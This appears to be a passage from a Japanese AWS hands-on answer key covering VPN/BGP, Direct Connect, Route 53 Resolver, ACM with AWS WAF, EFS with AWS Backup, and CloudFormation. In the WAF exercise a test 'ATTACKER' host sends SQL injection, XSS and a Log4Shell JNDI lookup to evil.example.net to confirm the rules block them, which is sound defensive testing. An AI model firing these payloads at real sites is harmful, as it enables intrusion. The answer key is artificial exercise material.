 authentication pre-share
 group 14
 hash sha
 lifetime 28800
exit
crypto isakmp key ＜トンネル 1 の事前共有鍵＞ address 203.0.113.100
crypto isakmp key ＜トンネル 2 の事前共有鍵＞ address 203.0.113.101
crypto ipsec transform-set AWS-TS esp-aes 128 esp-sha-hmac
 mode tunnel
exit
crypto ipsec profile AWS-VPN
 set transform-set AWS-TS
exit
interface Tunnel1
 description AWS ＜VPN 接続の ID＞ tunnel 1
 ip address 169.254.10.2 255.255.255.252
 ip tcp adjust-mss 1379
 tunnel source GigabitEthernet0/0
 tunnel destination 203.0.113.100
 tunnel mode ipsec ipv4
 tunnel protection ipsec profile AWS-VPN
 no shutdown
exit
interface Tunnel2
 description AWS ＜VPN 接続の ID＞ tunnel 2
 ip address 169.254.11.2 255.255.255.252
 ip tcp adjust-mss 1379
 tunnel source GigabitEthernet0/0
 tunnel destination 203.0.113.101
 tunnel mode ipsec ipv4
 tunnel protection ipsec profile AWS-VPN
 no shutdown
exit
router bgp 65000
 neighbor 169.254.10.1 remote-as 64512
 neighbor 169.254.11.1 remote-as 64512
 network 192.168.1.0 mask 255.255.255.0
exit
end
show ip bgp summary
show ip route bgp
```

ADMIN：

```
aws ec2 describe-vpn-connections --vpn-connection-ids $VPN --query 'VpnConnections[0].VgwTelemetry[].[Status,StatusMessage]' --output text
aws ec2 search-transit-gateway-routes --transit-gateway-route-table-id $RTP --filters Name=attachment.resource-type,Values=vpn --query 'Routes[].DestinationCidrBlock' --output text
for r in $PRT; do aws ec2 create-route --route-table-id $r --destination-cidr-block 192.168.0.0/16 --transit-gateway-id $TGW --query Return --output text; done
aws ec2 create-route --route-table-id $SRT --destination-cidr-block 192.168.0.0/16 --transit-gateway-id $TGW --query Return --output text
aws ec2 authorize-security-group-ingress --group-id $WSG --protocol tcp --port 80 --cidr 192.168.0.0/16 --query Return --output text
aws ec2 authorize-security-group-ingress --group-id $SSG --protocol tcp --port 80 --cidr 192.168.0.0/16 --query Return --output text
aws ec2 create-network-acl-entry --network-acl-id $ACL --ingress --rule-number 130 --protocol -1 --cidr-block 192.168.0.0/16 --rule-action allow
curl -s -m 5 http://10.139.11.10/; echo rc=$?
curl -s -m 5 http://10.200.1.10/; echo rc=$?
curl -s -m 3 http://10.146.1.10/; echo rc=$?
```

5. Direct Connect：DX ゲートウェイ（AS 64513）・トランジット VIF（VLAN 100）・TGW と関連付け、R1 に BGP

ADMIN：

```
DXC=$(aws directconnect describe-connections --query 'connections[0].connectionId' --output text); echo $DXC
DXGW=$(aws directconnect create-direct-connect-gateway --direct-connect-gateway-name minato-dxgw --amazon-side-asn 64513 --query directConnectGateway.directConnectGatewayId --output text)
aws directconnect create-transit-virtual-interface --connection-id $DXC --new-transit-virtual-interface-allocation virtualInterfaceName=minato-tvif,vlan=100,asn=65000,mtu=1500,amazonAddress=169.254.100.2/30,customerAddress=169.254.100.1/30,directConnectGatewayId=$DXGW --query virtualInterface.virtualInterfaceState --output text
aws directconnect create-direct-connect-gateway-association --direct-connect-gateway-id $DXGW --gateway-id $TGW --add-allowed-prefixes-to-direct-connect-gateway cidr=10.139.0.0/16 cidr=10.200.0.0/16 --query directConnectGatewayAssociation.associationState --output text
DATT=$(aws ec2 describe-transit-gateway-attachments --filters Name=resource-type,Values=direct-connect-gateway --query 'TransitGatewayAttachments[0].TransitGatewayAttachmentId' --output text); echo $DATT
aws ec2 associate-transit-gateway-route-table --transit-gateway-route-table-id $RTS --transit-gateway-attachment-id $DATT --query Association.State --output text
aws ec2 enable-transit-gateway-route-table-propagation --transit-gateway-route-table-id $RTP --transit-gateway-attachment-id $DATT --query Propagation.State --output text
aws ec2 enable-transit-gateway-route-table-propagation --transit-gateway-route-table-id $RTS --transit-gateway-attachment-id $DATT --query Propagation.State --output text
```

R1：

```
configure terminal
interface GigabitEthernet0/2
no shutdown
interface GigabitEthernet0/2.100
encapsulation dot1Q 100
ip address 169.254.100.1 255.255.255.252
exit
router bgp 65000
neighbor 169.254.100.2 remote-as 64513
end
show ip bgp summary
show ip bgp 10.139.0.0
show ip route 10.139.0.0
```

ADMIN：

```
aws directconnect describe-virtual-interfaces --query 'virtualInterfaces[0].bgpPeers[0].bgpStatus' --output text
aws ec2 search-transit-gateway-routes --transit-gateway-route-table-id $RTP --filters Name=route-search.exact-match,Values=192.168.1.0/24 --query 'Routes[0].TransitGatewayAttachments[0].ResourceType' --output text
curl -s -m 5 http://10.139.11.10/; echo rc=$?
```

6. Route 53 Resolver のインバウンド：DNS1 から minato.internal を転送する

ADMIN：

```
RSG=$(aws ec2 create-security-group --group-name resolver-sg --description 'route 53 resolver' --vpc-id $MV --query GroupId --output text)
aws ec2 authorize-security-group-ingress --group-id $RSG --ip-permissions IpProtocol=udp,FromPort=53,ToPort=53,IpRanges=[{CidrIp=192.168.0.0/16}] IpProtocol=tcp,FromPort=53,ToPort=53,IpRanges=[{CidrIp=192.168.0.0/16}] --query Return --output text
IN=$(aws route53resolver create-resolver-endpoint --name minato-inbound --creator-request-id in-1 --direction INBOUND --security-group-ids $RSG --ip-addresses SubnetId=$RA SubnetId=$RC --query ResolverEndpoint.Id --output text); echo $IN
aws route53resolver list-resolver-endpoint-ip-addresses --resolver-endpoint-id $IN --query 'IpAddresses[].Ip' --output text
aws route53resolver create-resolver-endpoint --name x --creator-request-id x --direction INBOUND --security-group-ids $RSG --ip-addresses SubnetId=$RA; echo rc=$?
```

DNS1：

```
cat >> /etc/named.conf <<'EOF'
zone "minato.internal" IN {
	type forward;
	forward only;
	forwarders { 10.139.11.11; 10.139.12.11; };
};
EOF
named-checkconf; echo rc=$?
systemctl reload named
dig +short @127.0.0.1 web1.minato.internal
```

ADMIN：

```
dig +short web1.minato.internal
curl -s -m 5 http://web1.minato.internal/; echo rc=$?
```

7. Resolver のアウトバウンドとルール：VPC から corp.minato.local を DNS1 に聞く

ADMIN：

```
OSG=$(aws ec2 create-security-group --group-name resolver-out-sg --description 'resolver outbound' --vpc-id $MV --query GroupId --output text)
OUT=$(aws route53resolver create-resolver-endpoint --name minato-outbound --creator-request-id out-1 --direction OUTBOUND --security-group-ids $OSG --ip-addresses SubnetId=$RA SubnetId=$RC --query ResolverEndpoint.Id --output text); echo $OUT
RULE=$(aws route53resolver create-resolver-rule --name corp-forward --creator-request-id r-1 --rule-type FORWARD --domain-name corp.minato.local --resolver-endpoint-id $OUT --target-ips Ip=192.168.1.53,Port=53 --query ResolverRule.Id --output text); echo $RULE
aws route53resolver associate-resolver-rule --resolver-rule-id $RULE --vpc-id $MV --query ResolverRuleAssociation.Status --output text
```

web1：

```
dnf install -y bind-utils >/dev/null 2>&1
dig +short intranet.corp.minato.local
dig +short www.example.com | tail -1
dig +short intranet.corp.minato.local @169.254.169.253
```

dev1：

```
dnf install -y bind-utils >/dev/null 2>&1
dig intranet.corp.minato.local | grep status
```

<!--SEC a147-->
## 解答例 お題 147 ACM・HTTPS・AWS WAF

ACM の公開証明書（DNS 検証）で ALB を HTTPS にし、AWS WAF の Web ACL で守る例です。ATTACKER はインターネットにいる試験用の端末です。

1. ID を変数に入れる。証明書を要求し、検証用の CNAME を確かめる（内部の名前は拒否）

ADMIN：

```
ZID=$(aws route53 list-hosted-zones-by-name --dns-name minato-shop.jp --query 'HostedZones[0].Id' --output text)
LB=$(aws elbv2 describe-load-balancers --names web-alb --query 'LoadBalancers[0].LoadBalancerArn' --output text)
ALB=$(aws elbv2 describe-load-balancers --names web-alb --query 'LoadBalancers[0].DNSName' --output text)
TG=$(aws elbv2 describe-target-groups --names web-tg --query 'TargetGroups[0].TargetGroupArn' --output text)
ALBSG=$(aws ec2 describe-security-groups --filters Name=group-name,Values=alb-sg --query 'SecurityGroups[0].GroupId' --output text)
CERT=$(aws acm request-certificate --domain-name minato-shop.jp --subject-alternative-names www.minato-shop.jp --validation-method DNS --query CertificateArn --output text); echo $CERT
aws acm describe-certificate --certificate-arn $CERT --query Certificate.Status --output text
aws acm describe-certificate --certificate-arn $CERT --query 'Certificate.DomainValidationOptions[].ResourceRecord.[Name,Value]' --output text | tee rr.txt
aws acm request-certificate --domain-name web1.minato.internal --validation-method DNS; echo rc=$?
```

2. 検証用の CNAME を Route 53 に作り、ISSUED を待つ

ADMIN：

```
aws acm wait certificate-validated --certificate-arn $CERT; echo rc=$?
while read N V; do aws route53 change-resource-record-sets --hosted-zone-id $ZID --change-batch "{\"Changes\":[{\"Action\":\"UPSERT\",\"ResourceRecordSet\":{\"Name\":\"$N\",\"Type\":\"CNAME\",\"TTL\":300,\"ResourceRecords\":[{\"Value\":\"$V\"}]}}]}" --query ChangeInfo.Status --output text; done < rr.txt
dig +short CNAME $(head -1 rr.txt | cut -f1)
aws acm wait certificate-validated --certificate-arn $CERT; echo rc=$?
aws acm describe-certificate --certificate-arn $CERT --query 'Certificate.[Status,Issuer,NotAfter,DomainValidationOptions[0].ValidationStatus]' --output text
```

3. alb-sg に 443、HTTPS:443 のリスナー、80 は HTTPS へ 301、頂点のエイリアス

ADMIN：

```
aws ec2 authorize-security-group-ingress --group-id $ALBSG --protocol tcp --port 443 --cidr 0.0.0.0/0 --query Return --output text
L443=$(aws elbv2 create-listener --load-balancer-arn $LB --protocol HTTPS --port 443 --certificates CertificateArn=$CERT --ssl-policy ELBSecurityPolicy-TLS13-1-2-2021-06 --default-actions Type=forward,TargetGroupArn=$TG --query 'Listeners[0].ListenerArn' --output text); echo $L443
L80=$(aws elbv2 describe-listeners --load-balancer-arn $LB --query 'Listeners[?Port==`80`].ListenerArn' --output text)
aws elbv2 modify-listener --listener-arn $L80 --default-actions 'Type=redirect,RedirectConfig={Protocol=HTTPS,Port=443,StatusCode=HTTP_301}' --query 'Listeners[0].DefaultActions[0].Type' --output text
aws route53 change-resource-record-sets --hosted-zone-id $ZID --change-batch "{\"Changes\":[{\"Action\":\"CREATE\",\"ResourceRecordSet\":{\"Name\":\"minato-shop.jp\",\"Type\":\"A\",\"AliasTarget\":{\"HostedZoneId\":\"Z14GRHDCWA56QT\",\"DNSName\":\"dualstack.$ALB\",\"EvaluateTargetHealth\":true}}}]}" --query ChangeInfo.Status --output text
aws acm describe-certificate --certificate-arn $CERT --query 'length(Certificate.InUseBy)'
aws acm delete-certificate --certificate-arn $CERT; echo rc=$?
```

4. インターネットから HTTPS と証明書を確かめる。ALB の名前そのものは証明書にない

ATTACKER：

```
curl -sI http://www.minato-shop.jp/about | grep -E '^HTTP|^Location'
curl -s https://www.minato-shop.jp/
curl -s https://minato-shop.jp/
curl -sv https://www.minato-shop.jp/ -o /dev/null 2>&1 | grep -E 'subject:|issuer:|subjectAltName|verify ok'
ALB=$(dig +short CNAME www.minato-shop.jp); dig +short www.minato-shop.jp | head -1
```

ADMIN：

```
curl -s https://$ALB/ >/dev/null; echo rc=$?
curl -sk https://$ALB/ | grep -c ap-northeast-1
```

5. IP セット blocklist と Web ACL minato-web-acl（共通・SQLi（カウント）・既知の不正な入力・レート制限）、ログ、ALB に関連付け

ADMIN：

```
IPS=$(aws wafv2 create-ip-set --name blocklist --scope REGIONAL --ip-address-version IPV4 --addresses 192.0.2.10/32 --query Summary.ARN --output text); echo $IPS
cat > rules.json <<EOF
[
 {"Name": "block-ip", "Priority": 0, "Statement": {"IPSetReferenceStatement": {"ARN": "$IPS"}}, "Action": {"Block": {}},
  "VisibilityConfig": {"SampledRequestsEnabled": true, "CloudWatchMetricsEnabled": true, "MetricName": "block-ip"}},
 {"Name": "common", "Priority": 10, "Statement": {"ManagedRuleGroupStatement": {"VendorName": "AWS", "Name": "AWSManagedRulesCommonRuleSet"}}, "OverrideAction": {"None": {}},
  "VisibilityConfig": {"SampledRequestsEnabled": true, "CloudWatchMetricsEnabled": true, "MetricName": "common"}},
 {"Name": "sqli", "Priority": 20, "Statement": {"ManagedRuleGroupStatement": {"VendorName": "AWS", "Name": "AWSManagedRulesSQLiRuleSet"}}, "OverrideAction": {"Count": {}},
  "VisibilityConfig": {"SampledRequestsEnabled": true, "CloudWatchMetricsEnabled": true, "MetricName": "sqli"}},
 {"Name": "bad-inputs", "Priority": 30, "Statement": {"ManagedRuleGroupStatement": {"VendorName": "AWS", "Name": "AWSManagedRulesKnownBadInputsRuleSet"}}, "OverrideAction": {"None": {}},
  "VisibilityConfig": {"SampledRequestsEnabled": true, "CloudWatchMetricsEnabled": true, "MetricName": "bad-inputs"}},
 {"Name": "rate-limit", "Priority": 40, "Statement": {"RateBasedStatement": {"Limit": 100, "EvaluationWindowSec": 300, "AggregateKeyType": "IP"}}, "Action": {"Block": {}},
  "VisibilityConfig": {"SampledRequestsEnabled": true, "CloudWatchMetricsEnabled": true, "MetricName": "rate-limit"}}
]
EOF
aws wafv2 check-capacity --scope REGIONAL --rules file://rules.json --query Capacity
ACL=$(aws wafv2 create-web-acl --name minato-web-acl --scope REGIONAL --default-action Allow={} --visibility-config SampledRequestsEnabled=true,CloudWatchMetricsEnabled=true,MetricName=minato-web-acl --rules file://rules.json --query Summary.ARN --output text); echo $ACL
aws logs create-log-group --log-group-name minato-waf
aws wafv2 put-logging-configuration --logging-configuration ResourceArn=$ACL,LogDestinationConfigs=arn:aws:logs:ap-northeast-1:123456789012:log-group:minato-waf; echo rc=$?
aws logs create-log-group --log-group-name aws-waf-logs-minato
aws wafv2 put-logging-configuration --logging-configuration ResourceArn=$ACL,LogDestinationConfigs=arn:aws:logs:ap-northeast-1:123456789012:log-group:aws-waf-logs-minato --query LoggingConfiguration.LogDestinationConfigs --output text
aws wafv2 associate-web-acl --web-acl-arn $ACL --resource-arn $LB
aws wafv2 get-web-acl-for-resource --resource-arn $LB --query 'WebACL.[Name,Capacity]' --output text
```

6. ATTACKER から攻撃を試す

ATTACKER：

```
curl -s -o /dev/null -w '%{http_code}\n' https://www.minato-shop.jp/
curl -s -o /dev/null -w '%{http_code}\n' 'https://www.minato-shop.jp/?id=1%27%20OR%20%271%27%3D%271'
curl -s -o /dev/null -w '%{http_code}\n' 'https://www.minato-shop.jp/?q=%3Cscript%3Ealert(1)%3C/script%3E'
curl -s -o /dev/null -w '%{http_code}\n' -A '' https://www.minato-shop.jp/
curl -s -o /dev/null -w '%{http_code}\n' -H 'X-Api-Version: ${jndi:ldap://evil.example.net/a}' https://www.minato-shop.jp/
curl -s 'https://www.minato-shop.jp/?q=%3Cscript%3E'
```

7. SQLi をカウントからブロックに（ロックトークン）

ADMIN：

```
ID=$(aws wafv2 list-web-acls --scope REGIONAL --query "WebACLs[?Name=='minato-web-acl'].Id" --output text)
TOKEN=$(aws wafv2 get-web-acl --name minato-web-acl --scope REGIONAL --id $ID --query LockToken --output text)
sed -i 's/"OverrideAction": {"Count": {}}/"OverrideAction": {"None": {}}/' rules.json
aws wafv2 update-web-acl --name minato-web-acl --scope REGIONAL --id $ID --default-action Allow={} --visibility-config SampledRequestsEnabled=true,CloudWatchMetricsEnabled=true,MetricName=minato-web-acl --rules file://rules.json --lock-token $TOKEN --query NextLockToken --output text
aws wafv2 update-web-acl --name minato-web-acl --scope REGIONAL --id $ID --default-action Allow={} --visibility-config SampledRequestsEnabled=true,CloudWatchMetricsEnabled=true,MetricName=minato-web-acl --rules file://rules.json --lock-token $TOKEN; echo rc=$?
aws wafv2 get-web-acl --name minato-web-acl --scope REGIONAL --id $ID --query 'WebACL.Rules[].[Name,keys(OverrideAction||Action)[0]]' --output text
```

ATTACKER：

```
curl -s -o /dev/null -w '%{http_code}\n' 'https://www.minato-shop.jp/?id=1%27%20OR%20%271%27%3D%271'
```

ADMIN：

```
NOW=$(date -u +%s)
aws wafv2 get-sampled-requests --web-acl-arn $ACL --rule-metric-name sqli --scope REGIONAL --time-window StartTime=$((NOW-3600)),EndTime=$NOW --max-items 10 --query 'SampledRequests[].[Action,Request.ClientIP,RuleNameWithinRuleGroup]' --output text
```

8. レート制限を確かめる

ATTACKER：

```
for i in $(seq 1 110); do curl -s -o /dev/null -w '%{http_code}\n' https://www.minato-shop.jp/; done | sort | uniq -c
```

ADMIN：

```
curl -s -o /dev/null -w '%{http_code}\n' https://www.minato-shop.jp/
```

9. WAF のログとメトリクス

ADMIN：

```
aws logs filter-log-events --log-group-name aws-waf-logs-minato --filter-pattern '{ $.action = "BLOCK" }' --query 'length(events)'
QID=$(aws logs start-query --log-group-name aws-waf-logs-minato --start-time $(($(date +%s)-3600)) --end-time $(date +%s) --query-string 'filter action="BLOCK" | stats count(*) as n by terminatingRuleId | sort n desc' --query queryId --output text)
aws logs get-query-results --query-id $QID --output text | head -20
aws cloudwatch get-metric-statistics --namespace AWS/WAFV2 --metric-name BlockedRequests --dimensions Name=WebACL,Value=minato-web-acl Name=Region,Value=ap-northeast-1 Name=Rule,Value=ALL --start-time $(date -u -d '-30 min' +%Y-%m-%dT%H:%M:%SZ) --end-time $(date -u +%Y-%m-%dT%H:%M:%SZ) --period 1800 --statistics Sum --query 'Datapoints[0].Sum'
```

10. ATTACKER を blocklist に入れる

ADMIN：

```
SID=$(aws wafv2 list-ip-sets --scope REGIONAL --query "IPSets[?Name=='blocklist'].Id" --output text)
T=$(aws wafv2 get-ip-set --name blocklist --scope REGIONAL --id $SID --query LockToken --output text)
aws wafv2 update-ip-set --name blocklist --scope REGIONAL --id $SID --addresses 192.0.2.10/32 203.0.113.66/32 --lock-token $T --query NextLockToken --output text
aws wafv2 get-ip-set --name blocklist --scope REGIONAL --id $SID --query 'IPSet.Addresses' --output text
T=$(aws wafv2 get-ip-set --name blocklist --scope REGIONAL --id $SID --query LockToken --output text)
aws wafv2 delete-ip-set --name blocklist --scope REGIONAL --id $SID --lock-token $T; echo rc=$?
```

ATTACKER：

```
sleep 1
curl -s -o /dev/null -w '%{http_code}\n' https://www.minato-shop.jp/
```

ADMIN：

```
curl -s https://www.minato-shop.jp/
```

<!--SEC a148-->
## 解答例 お題 148 Amazon EFS と AWS Backup

EFS を作って web1・web2 で同じファイルを使い、AWS Backup でバックアップと項目単位の復元をする例です。web1・web2 では、ADMIN で作ったファイルシステムの ID（fs-…）を FS に入れて使います。

1. ID を変数に入れる。efs-sg（2049 を web-sg から）、暗号化した minato-efs、マウントターゲットを private-a・private-c に

ADMIN：

```
MV=$(aws ec2 describe-vpcs --filters Name=tag:Name,Values=minato-vpc --query 'Vpcs[0].VpcId' --output text)
RA=$(aws ec2 describe-subnets --filters Name=tag:Name,Values=private-a --query 'Subnets[0].SubnetId' --output text); RC=$(aws ec2 describe-subnets --filters Name=tag:Name,Values=private-c --query 'Subnets[0].SubnetId' --output text)
WSG=$(aws ec2 describe-security-groups --filters Name=group-name,Values=web-sg --query 'SecurityGroups[0].GroupId' --output text)
W1=$(aws ec2 describe-instances --filters Name=tag:Name,Values=web1 --query 'Reservations[0].Instances[0].InstanceId' --output text)
ESG=$(aws ec2 create-security-group --group-name efs-sg --description 'EFS mount targets' --vpc-id $MV --query GroupId --output text)
aws ec2 authorize-security-group-ingress --group-id $ESG --protocol tcp --port 2049 --source-group $WSG --query Return --output text
FS=$(aws efs create-file-system --creation-token minato-efs --encrypted --performance-mode generalPurpose --throughput-mode elastic --tags Key=Name,Value=minato-efs Key=backup,Value=daily --query FileSystemId --output text); echo $FS
aws efs describe-file-systems --file-system-id $FS --query 'FileSystems[0].[Name,LifeCycleState,Encrypted,ThroughputMode]' --output text
for s in $RA $RC; do aws efs create-mount-target --file-system-id $FS --subnet-id $s --security-groups $ESG --query '[AvailabilityZoneName,IpAddress,LifeCycleState]' --output text; done
aws efs create-mount-target --file-system-id $FS --subnet-id $RA --security-groups $ESG; echo rc=$?
aws efs describe-mount-targets --file-system-id $FS --query 'length(MountTargets)'
```

2. web1 に amazon-efs-utils を入れ、TLS でマウントして fstab にも書く

web1：

```
FS=fs-＜ID＞   # ADMIN の echo $FS のとおり
dnf install -y amazon-efs-utils >/dev/null; echo rc=$?
mkdir -p /var/www/html/shared
mount -t efs -o tls $FS:/ /var/www/html/shared; echo rc=$?
df -h /var/www/html/shared | tail -1
mount | grep shared
echo '<h1>shared by web1</h1>' > /var/www/html/shared/hello.html
echo "$FS:/ /var/www/html/shared efs _netdev,tls 0 0" >> /etc/fstab
getent hosts $FS.efs.ap-northeast-1.amazonaws.com
```

3. web2 も fstab でマウントし、web1 のファイルが見えることを確かめる

web2：

```
FS=fs-＜ID＞
dnf install -y amazon-efs-utils >/dev/null
mkdir -p /var/www/html/shared
echo "$FS:/ /var/www/html/shared efs _netdev,tls 0 0" >> /etc/fstab
mount -a; echo rc=$?
cat /var/www/html/shared/hello.html
getent hosts $FS.efs.ap-northeast-1.amazonaws.com
ls -l /var/www/html/shared
```

web1：

```
curl -s http://＜web2 の IP＞/shared/hello.html
```

4. bastion からはマウントできない（efs-sg）。ファイルシステムの最上位は root の持ち物

bastion：

```
FS=fs-＜ID＞
dnf install -y amazon-efs-utils >/dev/null
mkdir -p /mnt/efs
mount -t efs -o tls $FS:/ /mnt/efs; echo rc=$?
```

web1：

```
su - ec2-user -c 'touch /var/www/html/shared/x.txt'; echo rc=$?
```

5. 再起動しても fstab（_netdev）でマウントされる

web1：

```
reboot
```

web1（再起動のあと、入り直して）：

```
sudo mount | grep -c shared
cat /var/www/html/shared/hello.html
```

6. アクセスポイント app-ap（/app、UID・GID 1000）

ADMIN：

```
AP=$(aws efs create-access-point --file-system-id $FS --posix-user Uid=1000,Gid=1000 --root-directory 'Path=/app,CreationInfo={OwnerUid=1000,OwnerGid=1000,Permissions=0755}' --tags Key=Name,Value=app-ap --query AccessPointId --output text); echo $AP
aws efs describe-access-points --file-system-id $FS --query 'AccessPoints[0].[Name,PosixUser.Uid,RootDirectory.Path,RootDirectory.CreationInfo.Permissions]' --output text
```

web1：

```
AP=fsap-＜ID＞   # ADMIN の echo $AP のとおり
mkdir -p /mnt/app
mount -t efs -o accesspoint=$AP $FS:/ /mnt/app; echo rc=$?
mount -t efs -o tls,accesspoint=$AP $FS:/ /mnt/app; echo rc=$?
touch /mnt/app/by-root.txt; ls -l /mnt/app
ls -l /var/www/html/shared
ls -l /var/www/html/shared/app
```

7. ファイルシステムポリシー（TLS なしを拒否）とライフサイクル

ADMIN：

```
cat > fsp.json <<EOF
{"Version": "2012-10-17", "Statement": [
 {"Sid": "DenyWithoutTLS", "Effect": "Deny", "Principal": {"AWS": "*"}, "Action": "*", "Resource": "arn:aws:elasticfilesystem:ap-northeast-1:123456789012:file-system/$FS", "Condition": {"Bool": {"aws:SecureTransport": "false"}}},
 {"Sid": "MountTargetsOnly", "Effect": "Allow", "Principal": {"AWS": "*"}, "Action": ["elasticfilesystem:ClientMount", "elasticfilesystem:ClientWrite", "elasticfilesystem:ClientRootAccess"], "Condition": {"Bool": {"elasticfilesystem:AccessedViaMountTarget": "true"}}}
]}
EOF
aws efs put-file-system-policy --file-system-id $FS --policy file://fsp.json --query FileSystemId --output text
aws efs put-lifecycle-configuration --file-system-id $FS --lifecycle-policies TransitionToIA=AFTER_30_DAYS TransitionToPrimaryStorageClass=AFTER_1_ACCESS --output text
```

web2：

```
mkdir -p /mnt/plain
mount -t nfs4 -o nfsvers=4.1 $FS.efs.ap-northeast-1.amazonaws.com:/ /mnt/plain; echo rc=$?
cat /var/www/html/shared/hello.html
```

8. AWS Backup：ロール minato-backup-role・ボールト minato-vault・プラン minato-daily（毎日 2:00 JST、35 日）・タグで選択

ADMIN：

```
aws iam create-role --role-name minato-backup-role --assume-role-policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Principal":{"Service":"backup.amazonaws.com"},"Action":"sts:AssumeRole"}]}' --query Role.Arn --output text
aws iam attach-role-policy --role-name minato-backup-role --policy-arn arn:aws:iam::aws:policy/service-role/AWSBackupServiceRolePolicyForBackup
aws iam attach-role-policy --role-name minato-backup-role --policy-arn arn:aws:iam::aws:policy/service-role/AWSBackupServiceRolePolicyForRestores
ROLE=arn:aws:iam::123456789012:role/minato-backup-role
aws backup create-backup-vault --backup-vault-name minato-vault --query BackupVaultArn --output text
cat > plan.json <<'EOF'
{"BackupPlanName": "minato-daily", "Rules": [{"RuleName": "daily-2am-jst", "TargetBackupVaultName": "minato-vault", "ScheduleExpression": "cron(0 17 * * ? *)",
  "StartWindowMinutes": 60, "CompletionWindowMinutes": 180, "Lifecycle": {"DeleteAfterDays": 35}}]}
EOF
PLAN=$(aws backup create-backup-plan --backup-plan file://plan.json --query BackupPlanId --output text); echo $PLAN
aws backup create-backup-selection --backup-plan-id $PLAN --backup-selection "{\"SelectionName\":\"tag-daily\",\"IamRoleArn\":\"$ROLE\",\"ListOfTags\":[{\"ConditionType\":\"STRINGEQUALS\",\"ConditionKey\":\"backup\",\"ConditionValue\":\"daily\"}]}" --query SelectionId --output text
aws backup get-backup-plan --backup-plan-id $PLAN --query 'BackupPlan.Rules[0].[RuleName,ScheduleExpression,Lifecycle.DeleteAfterDays]' --output text
sed 's/cron(0 17 \* \* ? \*)/cron(0\/5 * * * ? *)/' plan.json > plan5.json; aws backup create-backup-plan --backup-plan file://plan5.json; echo rc=$?
```

9. オンデマンドで EFS をバックアップ（backup.amazonaws.com を信頼しないロールは失敗）

ADMIN：

```
FSARN=arn:aws:elasticfilesystem:ap-northeast-1:123456789012:file-system/$FS
BAD=$(aws backup start-backup-job --backup-vault-name minato-vault --resource-arn $FSARN --iam-role-arn arn:aws:iam::123456789012:role/web-role --query BackupJobId --output text)
JOB=$(aws backup start-backup-job --backup-vault-name minato-vault --resource-arn $FSARN --iam-role-arn $ROLE --lifecycle DeleteAfterDays=7 --query BackupJobId --output text)
aws backup describe-backup-job --backup-job-id $JOB --query State --output text
sleep 6
aws backup describe-backup-job --backup-job-id $BAD --query '[State,StatusMessage]' --output text
aws backup describe-backup-job --backup-job-id $JOB --query '[State,ResourceType,PercentDone]' --output text
RP=$(aws backup list-recovery-points-by-backup-vault --backup-vault-name minato-vault --query 'RecoveryPoints[?ResourceType==`EFS`]|[0].RecoveryPointArn' --output text); echo $RP
```

10. 消したファイルを項目単位で復元する

web1：

```
rm -f /var/www/html/shared/hello.html
ls /var/www/html/shared
```

ADMIN：

```
cat > restore.json <<EOF
{"file-system-id": "$FS", "newFileSystem": "false", "Encrypted": "true", "PerformanceMode": "generalPurpose", "CreationToken": "restore-1", "ItemsToRestore": "[\"/hello.html\"]"}
EOF
RJ=$(aws backup start-restore-job --recovery-point-arn $RP --iam-role-arn $ROLE --resource-type EFS --metadata file://restore.json --query RestoreJobId --output text)
sleep 6
aws backup describe-restore-job --restore-job-id $RJ --query '[Status,CreatedResourceArn]' --output text
```

web2：

```
ls /var/www/html/shared
cat /var/www/html/shared/aws-backup-restore_*/hello.html
cp /var/www/html/shared/aws-backup-restore_*/hello.html /var/www/html/shared/
cat /var/www/html/shared/hello.html
```

11. EC2（web1）のバックアップ（AMI）と保護されたリソース。復旧ポイントのあるボールトは消せない

ADMIN：

```
J2=$(aws backup start-backup-job --backup-vault-name minato-vault --resource-arn arn:aws:ec2:ap-northeast-1:123456789012:instance/$W1 --iam-role-arn $ROLE --query BackupJobId --output text)
sleep 5
aws backup list-recovery-points-by-backup-vault --backup-vault-name minato-vault --query 'RecoveryPoints[].[ResourceType,ResourceName]' --output text
aws ec2 describe-images --owners self --query 'Images[].Name' --output text
aws backup list-protected-resources --query 'Results[].ResourceType' --output text
aws backup delete-backup-vault --backup-vault-name minato-vault; echo rc=$?
```

<!--SEC a149-->
## 解答例 お題 149 AWS CloudFormation

ADMIN の /root/cfn にある network.yaml・app.yaml で、スタックの作成・変更セット・ドリフト検出・削除をする例です。

1. テンプレートを検査し、スタック minato-network を作る（イベント・リソース・出力とエクスポート）

ADMIN：

```
cd /root
aws cloudformation validate-template --template-body file://cfn/network.yaml --query 'Parameters[].[ParameterKey,DefaultValue]' --output text
aws cloudformation validate-template --template-body file://cfn/app.yaml --query '[Capabilities,CapabilitiesReason]' --output text
aws cloudformation create-stack --stack-name minato-network --template-body file://cfn/network.yaml --query StackId --output text
aws cloudformation describe-stacks --stack-name minato-network --query 'Stacks[0].StackStatus' --output text
aws cloudformation wait stack-create-complete --stack-name minato-network; echo rc=$?
aws cloudformation describe-stack-events --stack-name minato-network --query 'StackEvents[0].[LogicalResourceId,ResourceStatus]' --output text
aws cloudformation list-stack-resources --stack-name minato-network --query 'length(StackResourceSummaries)'
aws cloudformation describe-stacks --stack-name minato-network --query 'Stacks[0].Outputs[].[OutputKey,OutputValue,ExportName]' --output text
aws ec2 describe-subnets --filters Name=tag:aws:cloudformation:stack-name,Values=minato-network --query 'Subnets[].CidrBlock' --output text; aws ec2 describe-subnets --filters Name=vpc-id,Values=$(aws cloudformation describe-stacks --stack-name minato-network --query "Stacks[0].Outputs[?OutputKey=='VpcId'].OutputValue" --output text) --query 'Subnets[].[CidrBlock,AvailabilityZone,MapPublicIpOnLaunch]' --output text
```

2. スタック minato-app（IAM があるので CAPABILITY_IAM）、WebUrl に curl

ADMIN：

```
aws cloudformation create-stack --stack-name minato-app --template-body file://cfn/app.yaml; echo rc=$?
aws cloudformation create-stack --stack-name minato-app --template-body file://cfn/app.yaml --capabilities CAPABILITY_IAM --query StackId --output text
aws cloudformation wait stack-create-complete --stack-name minato-app; echo rc=$?
URL=$(aws cloudformation describe-stacks --stack-name minato-app --query "Stacks[0].Outputs[?OutputKey=='WebUrl'].OutputValue" --output text); echo $URL
aws cloudformation list-imports --export-name minato-network-VpcId --output text
aws cloudformation describe-stack-resources --stack-name minato-app --query 'StackResources[].[LogicalResourceId,ResourceType,ResourceStatus]' --output text
curl -s $URL
```

3. 変更セット v2：InstanceType を t3.small、SG に SSH（198.51.100.2/32）→ 置き換えの有無を見て実行

ADMIN：

```
cp cfn/app.yaml cfn/app-v2.yaml
